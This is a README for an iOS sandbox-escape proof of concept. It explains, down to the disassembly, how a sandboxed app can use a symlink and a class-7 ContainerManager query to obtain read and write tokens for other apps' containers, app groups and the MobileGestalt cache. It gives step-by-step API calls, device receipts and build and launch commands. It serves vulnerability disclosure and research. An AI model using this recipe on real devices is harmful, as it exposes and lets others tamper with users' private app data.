# mcm-class7-sandbox-escape

A public, standalone proof of concept for a **class-7 `ContainerManager` sandbox
escape on iOS**: a normal, sandboxed app that owns **its own** app group can
obtain a `sandbox_extension` token for **another** app's container, **any** app
group, or a **SystemGroup** (including the MobileGestalt cache), by placing one
symlink inside its own container and issuing one MCM container query.

The bug is a **missing part-level containment check** in `containermanagerd`'s
`ContainerManagerCommon`. The requested "part" of a container query is turned
into a sandbox-extension path by pure string composition and is never
canonicalised; the only integrity gate validates the container **root** — which
is the caller's own genuine container — so it passes.

Labels used throughout: **[O]** = observed in the named binary/receipt,
**[I]** = inferred. Every address below is an **image VA** in the named image
(file offset = VA − image `__TEXT` `vmaddr`), not a file offset and not a runtime
address under ASLR.

This repository contains **no exploit payload and no kernel primitive**. It is a
filesystem reachability demonstration. See [Ceiling](#ceiling-and-non-goals).

---

## 1. Summary

| | |
|---|---|
| Component | `containermanagerd` / `ContainerManagerCommon` (the `MCM*` ObjC implementation) + the `libsystem_containermanager` client API |
| Primitive | class-7 `container_query` with `identifier = <caller's own app-group id>`, `part = 3` (`Library/Caches`), empty `partDomain`, flags `0x8100000000` |
| Precondition | the caller can create `<own app group>/Library/Caches` as a **symlink** to the victim path |
| Effect | `container_copy_sandbox_token` returns a token; `sandbox_extension_consume` returns a live handle; the caller's sandbox profile is widened to the **symlink-resolved** path for **read + write** |
| Root cause | the part URL is string-composed and never realpath'd; the only gate (`_checkIfSecureContainers:error:`) checks the container **root** |
| Reach **[O]** | any MCM app **Data** container, any **app group**, any **SystemGroup** (e.g. `systemgroup.com.apple.mobilegestaltcache`) |
| Not reachable **[O]** | raw non-container paths (e.g. `/private/var/mobile/Library/Preferences`, `/private/var/Keychains`) — the query returns a result but **no token** |
| Status in 27.2 | **not fixed**: all relevant symbols are SAME-LOGIC in the `24B156` image |

---

## 2. Affected versions and targets

All addresses in this file were read from these images **[O]**:

| Item | `24A446` | `24B156` |
|---|---|---|
| `ContainerManagerCommon` `__TEXT` `vmaddr` | `0x206f24000` | `0x207dfc000` |
| `libsystem_containermanager.dylib` `__TEXT` `vmaddr` | `0x207044000` | `0x207f48000` |
| Image label as recorded | "iOS 26.x, minos 27.0" | "iOS 27.2, minos 27.2" |

The device-confirmed reach in the campaign receipt was taken on **[O]**:
**iPhone 16e (`iPhone17,5`) / `t8140` / arm64e, build `23E254`, uid 501, app
container.** The same receipt records that build as iOS 26.4.1.

> **Version-label note [I].** The task brief for this repository described
> `23E254` as iOS 27; the campaign receipt records `23E254` as iOS 26.4.1. Both
> labels are reproduced here verbatim rather than reconciled, because the reach
> claim depends on the build number (`23E254`) and not on the marketing version.
> Nothing in this repository resolves that discrepancy.

**Fix status [O].** The static analysis compared `ContainerManagerCommon` from
`24A446` and `24B156` instruction-by-instruction with shared-cache stub targets
normalised to selector names:

| Function | `24A446` | `24B156` | Result |
|---|---|---|---|
| `-[MCMContainerPath urlForPart:partDomain:error:]` | `0x206f38e48` | `0x207e10954` | SAME-LOGIC (167 insns) |
| `-[MCMCommandQuery _checkIfSecureContainers:error:]` | `0x206fc573c` | `0x207e9e8a0` | SAME-LOGIC (134) |
| `-[MCMCommandQuery _checkIfSecureURL:error:]` | `0x206fc5954` | `0x207e9eab8` | SAME-LOGIC (90) |
| `-[MCMResultQuery _compileContainerDataForIndex:...]` | `0x206f4c7a8` | `0x207e2325c` | SAME-LOGIC (240) |
| `-[MCMResultQuery _tokenForContainerPath:containerIdentity:]` | `0x206f4cbc0` | `0x207e23674` | SAME-LOGIC (93) |
| `_container_paths_copy_part_subpath` | `0x20705dda8` | `0x207f521d8` | identical (68 insns) |

The only query-path symbol that changed is
`-[MCMCommandQuery _queryPlanWithIdentifiers:containerConfig:clientIdentity:error:]`
(`0x206f4d1ac` → `0x207e23c60`), and it belongs to the unrelated
**container-instance** feature (`coexistingInstances`, `defaultInstanceUUID`,
`instanceUUID`), not to a containment check **[O]**. So the missing check is
still missing in the newer image as far as static evidence shows **[O]**; this
is a static presence verdict, not a device re-run.

---

## 3. The mint chain

Class-7 query, `identifier` = the caller's **own** app-group id, `part = 3`,
`partDomain` **unset**, flags `0x8100000000`. Addresses are `24A446` image VAs
in `ContainerManagerCommon`, except where `lcm` marks
`libsystem_containermanager` **[O]**:

```
-[MCMCommandQuery execute]                                0x206f37e94
  -> -[MCMCommandQuery _processContainers:finalize:]      0x206f2e678
  -> -[MCMCommandQuery _finalizeWithContainers:error:]    0x206f49db8
       -> -[MCMCommandQuery _checkIfSecureContainers:error:]   0x206fc573c   <- the only integrity gate
       -> -[MCMResultQuery _compileContainerDataForIndex:...]  0x206f4c7a8
            -> -[MCMContainerPath urlForPart:partDomain:error:] 0x206f38e48   (via stub 0x2080d6f80)
            -> -[MCMResultQuery _tokenForContainerPath:...]     0x206f4cbc0
                 -> -[MCMSandboxExtension tokenForPart:partDomain:error:]  0x206f2a508
                      -> -[MCMContainerPath urlForPart:partDomain:error:]  0x206f2a704
                      -> _container_sandbox_issue_custom_extension
                             (lcm 0x20704a8d8, call site 0x206f2ac74)
```

The access gate is **class-scoped** and separate from the path **[O]**:

```
-[MCMCommandQuery _canAccessAllContainersWithEntitlements:]         0x206f35574
  -> -[MCMEntitlements isAllowedToPerformOperationType:
        forAllContainersOfContainerConfig:part:partDomain:access:]  0x206f489c0
```

It admits the query when the caller's entitlement bits allow the class, or when
the generic `isAllowedWithContainerConfig:part:partDomain:operation:access:`
sub-check admits it. It inspects `part`/`partDomain` only through that generic
sub-check, never the resolved target path **[O]**.

---

## 4. Root cause

### 4.1 The only path-integrity gate validates the container root

`-[MCMCommandQuery _checkIfSecureContainers:error:]` **`0x206fc573c`** is the
sole caller of `_checkIfSecureURL:error:` in the image (only call site
`0x206fc5834`) **[O]**:

```
206fc5790  bl  0x2080d49f0   ; objc_msgSend("hasDynamicProtection")
206fc579c  cbz w23, 0x206fc5888                  ; false -> securedByPlatformPolicy branch
206fc5808  bl  0x2080d3e80   ; objc_msgSend("containerPath")
206fc5814  bl  0x2080d3d50   ; objc_msgSend("containerDataURL")   <- the container DATA ROOT
206fc5830  mov x2, x25                           ; x2 = containerDataURL
206fc5834  bl  0x2080d24d0   ; objc_msgSend("_checkIfSecureURL:error:")
...
206fc58cc  mov w2, #0xa1     ; 161
206fc58d0  mov w3, #0x6      ; category 6   -> MCMError(0xa1, 6)
```

`_checkIfSecureURL:error:` (`0x206fc5954`) builds an `MCMFileHandle`
(`_OBJC_CLASS_$_MCMFileHandle` `0x2708810a8`) on the **root** URL and calls
`checkAppContainerProtection:error:`; on failure it raises `MCMError` `0x90`
(144) or `0xa1` (161) **[O]**.

In other words the daemon asks *"is this container root a real app container?"* —
which it is, because the container root is the caller's own app-group
container. **The requested part is never read, resolved, or containment-tested
here.**

### 4.2 The part URL is string composition only

`-[MCMContainerPath urlForPart:partDomain:error:]` **`0x206f38e48`** **[O]**:

```
206f38e88  sub  x8, x21, #0x2
206f38e8c  cmp  x8, #0x5
206f38e90  b.hs 0x206f38f40           ; part < 2 or part > 6 -> error 0x26(38)/category 3
206f38edc  bl   0x2080d3d50          ; objc_msgSend("containerDataURL")
206f38f0c  bl   0x208001240          ; objc_msgSend("URLByAppendingPathComponent:isDirectory:")
206f390d4  ...  brk #0x1             ; part == 1 -> trap
```

`_container_paths_copy_part_subpath(class, part, partDomain)`
(`lcm` **`0x20705dda8`**) is a pure string builder **[O]**:

```
20705de2c  cbz  x2, 0x20705de78      ; partDomain == NULL -> empty-domain branch
20705de6c  bl   0x2081321c0          ; partDomain != NULL -> asprintf("%s/%s", subpath, domain)
20705de78  bl   0x2081326e0          ; partDomain == NULL -> strdup(subpath)
```

Both arms are string formatting. **Neither performs a filesystem access, a
`realpath`, or a containment test [O].**

Part constants (resolved from the constant pool) **[O]**:

| `part` | subpath | domain format |
|---|---|---|
| 2 | `Library/Preferences` (`0x207078b67`) | `%s/%s.plist` (`0x2070767ba`) |
| 3 | `Library/Caches` (`0x207078b58`) | `%s/%s` (`0x2070767c6`) |
| 4 | `Documents` (`0x207078b7f`) | `%s/%s` |
| 5 | `tmp` (`0x207078b7b`) | `%s/%s` |
| 6 | `SystemData` (`0x207078b89`) | `%s/%s` |

### 4.3 The minted token is the unresolved path

`-[MCMResultQuery _compileContainerDataForIndex:container:infos:tokens:error:]`
**`0x206f4c7a8`** **[O]**:

```
206f4c8e0  bl   0x2080d6f80   ; objc_msgSend("urlForPart:partDomain:error:")  -> x24 (part URL)
206f4c93c  bl   0x2080d3540   ; objc_msgSend("_tokenForContainerPath:containerIdentity:") -> x26
206f4c968  bl   0x2080013a0   ; objc_msgSend("UTF8String")   (xpc-append the token)
206f4c9a0  bl   0x208009ab0   ; objc_msgSend("fileSystemRepresentation") of the same URL
206f4c9ac  bl   0x20704c9dc   ; _container_object_set_path(container, <unresolved path>)
```

Between `urlForPart:` and `_container_sandbox_issue_custom_extension` there is
**no** `realPathForURL:`, **no** `URLByResolvingSymlinksInPath`, **no**
`containerPathForRealPath` **[O]**. The string handed to the extension service
is `<registered container path>/Library/Caches` — the queried, **unresolved**
path (the symlink). The kernel sandbox resolves it to the victim later, when
the client consumes or uses the extension.

### 4.4 The containment machinery exists, but not on this path

Call-site maps in `ContainerManagerCommon` (built by decoding shared-cache
selector stubs) **[O]**:

| Selector | `24A446` callers | `24B156` callers |
|---|---|---|
| `realPathForURL:ifChildOfURL:` | `0x206f9b4e0`, `0x206f9b53c` — both `-[MCMCommandStageSharedContent execute]` | `MCMCommandStageSharedContent execute` only |
| `realPathForURL:isDirectory:error:` | `_realPathForURL:allowNonExistentPathComponents:`, `mountPointForURL:error:`, `MCMPlistReadOnly _urlByResolvingConfigName:`, `MCMCommandDeleteUserManagedAsset execute` ×2, `containerPathForRealPath` | same family |
| `containerPathForRealPath` | `MCMLibraryRepair`, `MCMContainerCacheEntry _metadataFromContainerPath:` | same |
| `_checkIfSecureURL:error:` | `_checkIfSecureContainers:error:+0xf8` only | `_checkIfSecureContainers:error:` only |

`realPathForURL:ifChildOfURL:` exists in both images (`0x206f78a90` /
`0x207e50ec8`) and is **never** on the query path. There is **no part-level
containment check anywhere on the class-7 query/mint path** in either build
**[O]**.

### 4.5 Why the token resolves outside the container

**Root cause, one paragraph.** The query/mint path treats the requested part as
pure string composition and never canonicalises it. The sole integrity gate
(`_checkIfSecureContainers:`) proves only that the container *root* is an app
container; the container root here is the caller's own app-group container,
which is genuine, so the gate passes. `urlForPart:partDomain:error:` then
concatenates the part subpath onto the container data URL with no filesystem
access, and `tokenForPart:partDomain:error:` hands that literal string to
`_container_sandbox_issue_custom_extension`. Because the symlink
(`<own group>/Library/Caches` → victim) is resolved by the **kernel sandbox** at
extension-consume / path-lookup time and not by `containermanagerd` at mint
time, the daemon mints a token whose path, once resolved, is the victim. The
missing check is the **part-level containment test**.

---

## 5. The primitive, step by step

1. The app is signed with one app group it owns (example:
   `group.example.mcmclass7poc`). That app's container root is genuine.
2. The app replaces `<own app group>/Library/Caches` with a symlink whose target
   is the victim path. `<own group>` is inside its own container, so nothing
   is violated by creating it.
3. The app issues a class-7 `container_query`:
   `container_query_set_group_identifiers(q, <own group id>)`,
   `container_query_operation_set_part(q, 3)`, flags `0x8100000000`, and
   **no** `container_query_operation_set_part_domain` call.
4. `container_query_get_single_result` returns a container result;
   `container_copy_sandbox_token` returns a token string.
5. `sandbox_extension_consume(token)` returns a live handle ≥ 0. The app's
   profile now admits the **resolved** victim path for read and write.
6. The app releases the handle (`sandbox_extension_release`) and restores its
   own `Library/Caches`. The profile narrowing on release is real **[O]**.

### 5.1 Device-confirmed reach (campaign receipt, build `23E254`) **[O]**

| Target class | Control `open` (no token) | Token | I/O under the target |
|---|---|---|---|
| Another app **Data** container | DENIED `errno=1` | issued (`handle=2`) | `opendir` 6 entries; write + readback 25 B |
| Another **app group** | DENIED `errno=1` | issued (`handle=5`) | `opendir` 2 entries; write + readback 25 B |
| **SystemGroup** `systemgroup.com.apple.mobilegestaltcache` | DENIED `errno=1` | issued (`handle=4`) | read plist 96 B (`bplist00`); write + readback 25 B |
| **SystemGroup** `systemgroup.com.apple.configurationprofiles` | DENIED `errno=1` | issued (`handle=5`) | `READ` on a dir → `EISDIR` (access granted) |
| `/private/var/mobile/Library/Preferences` | DENIED `errno=1` | **no token** (`-4`/`-5`) | — |
| `/private/var/Keychains` | DENIED `errno=1` | **no token** | — |

Baseline control: with no token, both `open(victim)` and `opendir(victim)` fail
with `errno=1` (`EPERM`). The token is what widens the profile; the result is not
a bookkeeping artifact **[O]**.

The MobileGestalt cache detail, verbatim from the receipt **[O]**:

```
CONTROL open(target)=DENIED errno=1
symlink installed
query accepted; token consumed handle=4
READ   .../Library/Caches/com.apple.MobileGestalt.plist -> 96 B  62706c6973743030   (bplist00)
WRITE  .../Library/Caches/sbxprobe.txt -> 25 B; readback="sbmcm-escape-write-probe"
LS     .../Library/Caches -> 1 entries: com.apple.MobileGestalt.plist
```

The plist itself was **not** modified during that run (soft-brick risk), and the
probe file was removed **[O]**. `open(O_WRONLY|O_CREAT|O_TRUNC)` on the plist is
the same syscall as the probe, so the write capability is present **[O]**.

---

## 6. Ceiling and non-goals

The primitive grants **filesystem read and write reach** to a target directory
**through a consumed sandbox extension**. It does **not**:

* grant a **task port** to another process (this is a filesystem profile
  widening, not a kernel primitive);
* therefore **decrypt App Store apps**: a FairPlay app's `__TEXT` stays
  ciphertext on disk (`LC_ENCRYPTION_INFO_64` `cryptid != 0`) even when the
  container is readable. Copying the bundle is possible; running the copied
  binary is not. The receipt records exactly this distinction (a sideloaded app
  has `cryptid=0` and is usable; an App Store app does not) **[O]**;
* provide kernel read/write. The receipt states `kread backend: NONE`,
  `kwrite backend: NONE` **[O]**;
* reach **raw non-container system paths**: those return a query result with no
  token. The daemon's boundary is *"is this an MCM-managed container"*, not
  *"is this our own container"* **[O]**.

The escape's own precondition is also its limit: it works only where the caller
can create the `<own group>/Library/Caches` symlink, i.e. inside a container it
already owns. The daemon never inspects the symlink target **[O]**.

---

## 7. Repository layout

```
mcm-class7-sandbox-escape/
├── README.md                 this file
├── LICENSE                   MIT
├── .gitignore                Xcode / Swift artifacts
├── build.sh                  host-side type-check + arm64 iOS link (+ optional codesign)
├── CLAUDE.md                 L1 project map (GEB fractal documentation)
└── POC/
    ├── main.swift            the PoC: mint, consume, prove, clean up
    ├── Info.plist            minimal app Info.plist
    ├── PoC.entitlements      the only needed entitlement: com.apple.security.application-groups
    └── CLAUDE.md             L2 module map
```

## 8. Build

The PoC is one Swift file with no third-party dependencies. It resolves every
MCM symbol with `dlopen`/`dlsym` at run time, exactly as the campaign client
does, so it does not link `libsystem_containermanager` (a non-public dylib) and
does not need a private SDK.

```sh
# type-check only — this is the host-side proof, no device needed
xcrun -sdk iphoneos swiftc -typecheck -target arm64-apple-ios17.0 POC/main.swift

# full host-side build (link an unsigned arm64 iOS executable into build/)
APP_GROUP=group.example.mcmclass7poc ./build.sh

# with a signing identity: also produce and sign build/MCMPoC.app
SIGN_IDENTITY="Apple Development: you@example.com" \
APP_GROUP=group.example.mcmclass7poc BUNDLE_ID=com.example.mcmclass7poc ./build.sh
```

On the host used to prepare this repo, the observed results were:

```
$ xcrun --sdk iphoneos --show-sdk-path
/Applications/Xcode.app/Contents/Developer/Platforms/iPhoneOS.platform/Developer/SDKs/iPhoneOS27.2.sdk

$ xcrun -sdk iphoneos swiftc -typecheck -target arm64-apple-ios17.0 POC/main.swift
(no output, exit 0)

$ xcrun -sdk iphoneos swiftc -O -target arm64-apple-ios17.0 -o build/mcm-class7-poc POC/main.swift
$ file build/mcm-class7-poc
build/mcm-class7-poc: Mach-O 64-bit executable arm64      # LC_BUILD_VERSION platform 2 (iOS), minos 17.0, sdk 27.2
```

## 9. Running the PoC

The PoC must run **inside** the sandboxed app (it needs the app's own app-group
entitlement and container). It is a command-line executable, so launch it with
arguments, or wire it into the app's UI and pass the same flags.

```
usage: mcm-class7-poc [options]

  --target <abs-path>   path the minted token should reach
                        (default: the MobileGestalt cache SystemGroup Caches dir)
  --group <id>          own app group id; default: first entitled group
  --read <rel-path>     file to read under --target when it is a directory
  --part <n>            MCM part (3 = Library/Caches) [3]
  --flags <hex>         query flags [0x8100000000]
  --timeout <sec>       bound on container_query_get_single_result [8]
  --no-write            skip the write probe entirely
  --dry-run             install the symlink and run the controls only
```

Example (device, after install):

```sh
xcrun devicectl device process launch --device <UDID> --console \
    com.example.mcmclass7poc -- --target /private/var/mobile/Containers/Data/Application
```

What each step prints:

| Step | Meaning |
|---|---|
| `resolve own app group` | the app group id, from `--group`, `MCM_POC_GROUP`, or the app's own entitlements |
| `control open(target) denied` | **before** any token: must be `DENIED errno=1`, otherwise nothing is demonstrated |
| `install symlink` | `<own group>/Library/Caches` moved aside and replaced by a symlink |
| `resolve MCM symbols` | all 11 required MCM/xpc/libSystem symbols found |
| `mint + consume class-7 token` | the escape: `handle >= 0` means a live extension |
| `opendir(target) under token` | directory listing through the token |
| `read <file>` | file read through the token (hex + text preview) |
| `write probe` / `remove write probe` | one 0600 temp file, written, read back, unlinked |
| `release token + re-check control` | `open(target)` must be `DENIED` again |
| `restore <group>/Library/Caches` | the moved-aside entry is put back |

The tool **never** modifies a pre-existing file. The only write it performs is
its own `mcm-class7-poc-<pid>.tmp` probe, which it removes. The original
`Library/Caches` directory is **moved**, not deleted, and restored on every exit
path (including failures), through a `defer`.

### Verification status of this repository

* Host-side **type-check and link**: performed, exit 0 (see §8) **[O]**.
* Device execution of **this** PoC: **not performed**. No device was attached
  while preparing this repository. The device reach table in §5.1 is quoted from
  the campaign receipt for the *same primitive*, not re-observed here **[O for
  the receipt / not re-verified by this repo]**.

## 10. Entitlements

`POC/PoC.entitlements` sets exactly one capability: an app group the app owns.

```xml
<key>com.apple.security.application-groups</key>
<array><string>__APP_GROUP_ID__</string></array>
```

The group name is a **placeholder / example**. It need not be
`group.com.sptm-lab.sbx` or any particular id, and this repository makes no use
of that id: the only requirement is that the id matches an app group in the
app's provisioning profile and container. `build.sh` substitutes `$APP_GROUP`.

**`com.apple.security.app-sandbox`: [I], unverified which value the original
run used.**

* The campaign client's entitlements file recorded only
  `com.apple.security.app-sandbox = false` plus an unrelated `ane` key **[O]**.
  That file has no `application-groups` entry, so it was not the source of the
  group used by the working run; the group came from the signed profile **[I]**.
* For the primitive to be meaningful the process must be **sandboxed** (the
  campaign receipt's control `open` is `EPERM`, which proves a restrictive
  profile was in force) **[O]**. With no profile at all, `open(victim)` would
  simply succeed at the control step and the PoC reports
  `target is ALREADY readable without a token`.
* Therefore: **test both.** Set `com.apple.security.app-sandbox` to `true` (the
  template default) for a normal sandboxed build, and to `false` only if your
  provisioning profile omits it. Whichever value you use, confirm the control
  step is `DENIED` — that is the assertion that makes the later `PASS`
  meaningful.

## 11. References

* `ContainerManagerCommon` and `libsystem_containermanager` from the `24A446`
  and `24B156` dyld shared-cache images (addresses in §2–§4) **[O]**.
* The campaign static root-cause writeup and the device reach receipt
  (`sptm-lab`, 2026-12-11), from which §4 and §5.1 are derived **[O]**.
* The campaign client `JBApp/SandboxProbes.swift` (`sbmcm wq`), which this PoC
  reduces to its minimum. No code is shared with it.

## 12. License

MIT. See `LICENSE`.
